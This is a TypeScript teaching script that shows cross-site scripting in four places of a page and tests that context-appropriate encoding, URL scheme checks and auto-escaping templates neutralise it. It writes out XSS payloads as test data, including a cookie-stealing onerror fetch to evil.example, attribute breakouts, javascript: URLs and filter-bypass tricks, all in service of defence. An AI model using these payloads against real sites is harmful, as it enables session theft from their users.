/**
 * The same attacks in four places of a page, and the encoding that fits each place.
 * Run: npx tsx 08-security/03-xss/code/xss.ts
 */
import assert from "node:assert/strict";

/** A very small reader for HTML: finds the tags and attributes that a browser would see. For this demo only, not for filtering. */
function parse(html: string) {
  const found: { tag: string; attrs: Record<string, string> }[] = [];
  let i = 0;
  while ((i = html.indexOf("<", i)) !== -1) {
    const open = /^<([a-z][a-z0-9]*)/i.exec(html.slice(i));
    if (!open) { i++; continue; }
    i += open[0].length;
    const el = { tag: open[1].toLowerCase(), attrs: {} as Record<string, string> };
    found.push(el);
    for (;;) {
      const a = /^[\s/]*([^\s=>/]+)(?:\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]*)))?/.exec(html.slice(i));
      if (!a) break;
      i += a[0].length;
      el.attrs[a[1].toLowerCase()] = decode(a[2] ?? a[3] ?? a[4] ?? "");
    }
    if (el.tag === "script") { const end = html.toLowerCase().indexOf("</script", i); i = end === -1 ? html.length : end; }
  }
  return found;
}
const decode = (s: string) => s.replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&quot;/g, '"').replace(/&#39;/g, "'").replace(/&amp;/g, "&");
/** Would anything of the attacker run? */
const runs = (html: string, ownScripts = 0) => {
  const els = parse(html);
  return els.filter((e) => e.tag === "script").length > ownScripts
    || els.some((e) => Object.entries(e.attrs).some(([k, v]) => k.startsWith("on") || (k === "href" && /^[\s\x00-\x1f]*javascript:/i.test(v))));
};

// 1. Text between tags: turn the five special characters into entities
const esc = (s: unknown) => String(s).replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" })[c]!);
const image = `<img src=x onerror="fetch('https://evil.example/?c='+document.cookie)">`;
assert.ok(runs(`<p>${image}</p>`));
assert.ok(!runs(`<p>${esc(image)}</p>`));
console.log("in text:     ", esc(image).slice(0, 60) + "…");

// 2. Attributes: the same encoding, but only together with quotes
const breakout = `" onmouseover="alert(1)`;
assert.ok(runs(`<input value="${breakout}">`));
assert.ok(!runs(`<input value="${esc(breakout)}">`));
const noSpecials = "x onmouseover=alert(1)";
assert.equal(esc(noSpecials), noSpecials); // nothing to encode
assert.ok(runs(`<input value=${esc(noSpecials)}>`)); // so without quotes it still breaks out
console.log("in attribute: safe with quotes, unsafe without");

// 3. Links: encoding does not help, because the attack contains no special characters
const link = "javascript:alert(document.domain)";
assert.ok(runs(`<a href="${esc(link)}">my page</a>`));
function safeUrl(input: string) {
  try {
    const u = new URL(input, "https://shop.example");
    return ["http:", "https:", "mailto:"].includes(u.protocol) ? u.href : "#";
  } catch { return "#"; }
}
for (const bad of [link, "JaVaScRiPt:alert(1)", " javascript:alert(1)", "java\nscript:alert(1)", "data:text/html,<script>alert(1)</script>"])
  assert.equal(safeUrl(bad), "#", bad);
assert.equal(safeUrl("/profile?a=1"), "https://shop.example/profile?a=1");
assert.equal(safeUrl("https://ada.example/"), "https://ada.example/");
console.log("in a link:    the scheme is checked against a list");

// 4. Data inside <script>: JSON alone is not enough, since the browser looks for </script> first
const profile = { name: "</script><script>alert(1)</script>" };
assert.ok(runs(`<script>const me = ${JSON.stringify(profile)}</script>`, 1));
const forScript = (v: unknown) => JSON.stringify(v).replace(/[<>&\u2028\u2029]/g, (c) => "\\u" + c.charCodeAt(0).toString(16).padStart(4, "0"));
assert.ok(!runs(`<script>const me = ${forScript(profile)}</script>`, 1));
assert.deepEqual(JSON.parse(forScript(profile)), profile); // still the same data
console.log("in a script: ", forScript(profile));

// 5. Templates that encode by themselves. Whoever wants raw HTML has to say so
class Raw { constructor(readonly html: string) {} }
const html = (parts: TemplateStringsArray, ...values: unknown[]) =>
  new Raw(parts.reduce((out, p, i) => out + p + (i < values.length ? render(values[i]) : ""), ""));
const render = (v: unknown): string => (v instanceof Raw ? v.html : Array.isArray(v) ? v.map(render).join("") : v == null || v === false ? "" : esc(v));
const comments = [{ by: "ada", text: "Nice!" }, { by: "<b>eve</b>", text: image }];
const page = html`<ul>${comments.map((c) => html`<li title="${c.by}">${c.text}</li>`)}</ul>`;
assert.ok(!runs(page.html));
assert.deepEqual(parse(page.html).map((e) => e.tag), ["ul", "li", "li"]); // only our own tags
console.log("template:    ", page.html.slice(0, 90) + "…");

// 6. Why removing bad words does not work
const filter = (s: string) => s.replace(/<script>/gi, "");
for (const trick of ["<scr<script>ipt>alert(1)</script>", "<script >alert(1)</script>", "<svg onload=alert(1)>"]) assert.ok(runs(filter(trick)), trick);
console.log("filter for <script>: three of three tricks get through");
